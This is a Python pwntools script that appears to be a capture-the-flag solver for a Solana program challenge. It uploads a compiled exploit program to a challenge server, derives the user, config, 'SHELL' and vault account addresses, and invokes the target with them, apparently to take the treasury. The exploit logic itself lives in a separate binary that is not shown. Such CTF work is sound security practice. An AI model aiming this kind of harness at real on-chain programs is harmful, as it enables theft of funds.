#!/usr/bin/env python3
from pwn import *
from solders.pubkey import Pubkey as PublicKey
from solders.system_program import ID
import base58
import os
import sys
import subprocess

context.log_level = "info"

HOST = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 1337

os.environ["PATH"] = (
    f"{os.environ.get('HOME','')}/.cargo/bin:"
    f"{os.environ.get('HOME','')}/.local/share/solana/install/active_release/bin:"
    + os.environ.get("PATH", "")
)

if not os.path.exists("target/deploy/solve.so"):
    res = subprocess.run(["cargo", "build-sbf"], text=True)
    if res.returncode != 0:
        print("[-] cargo build-sbf failed. Run: bash build_fix.sh")
        sys.exit(1)

solve_path = "target/deploy/solve.so"
if not os.path.exists(solve_path):
    print(f"[-] {solve_path} was not created")
    sys.exit(1)
solve = open(solve_path, "rb").read()

r = remote(HOST, PORT)

r.recvuntil(b"program pubkey: ")
r.sendline(b"5PjDJaGfSPJj4tFzMRCiuuAasKg5n8dJKXKenhuwyexx")
r.recvuntil(b"program len: ")
r.sendline(str(len(solve)).encode())
r.send(solve)

r.recvuntil(b"program: ")
market = PublicKey.from_string(r.recvline().strip().decode())
r.recvuntil(b"user: ")
user = PublicKey.from_string(r.recvline().strip().decode())

user_config, _ = PublicKey.find_program_address([bytes(user), b"USER"], market)
config, _ = PublicKey.find_program_address([b"CONFIG"], market)
shell, _ = PublicKey.find_program_address([b"SHELL"], market)
treasury, _ = PublicKey.find_program_address([b"VAULT"], market)

r.sendline(b"7")
r.sendline(b"x " + str(market).encode())
r.sendline(b"ws " + str(user).encode())
r.sendline(b"w " + str(user_config).encode())
r.sendline(b"w " + str(config).encode())
r.sendline(b"w " + str(shell).encode())
r.sendline(b"w " + str(treasury).encode())
r.sendline(b"x " + str(ID).encode())

r.sendline(b"0")

r.interactive()
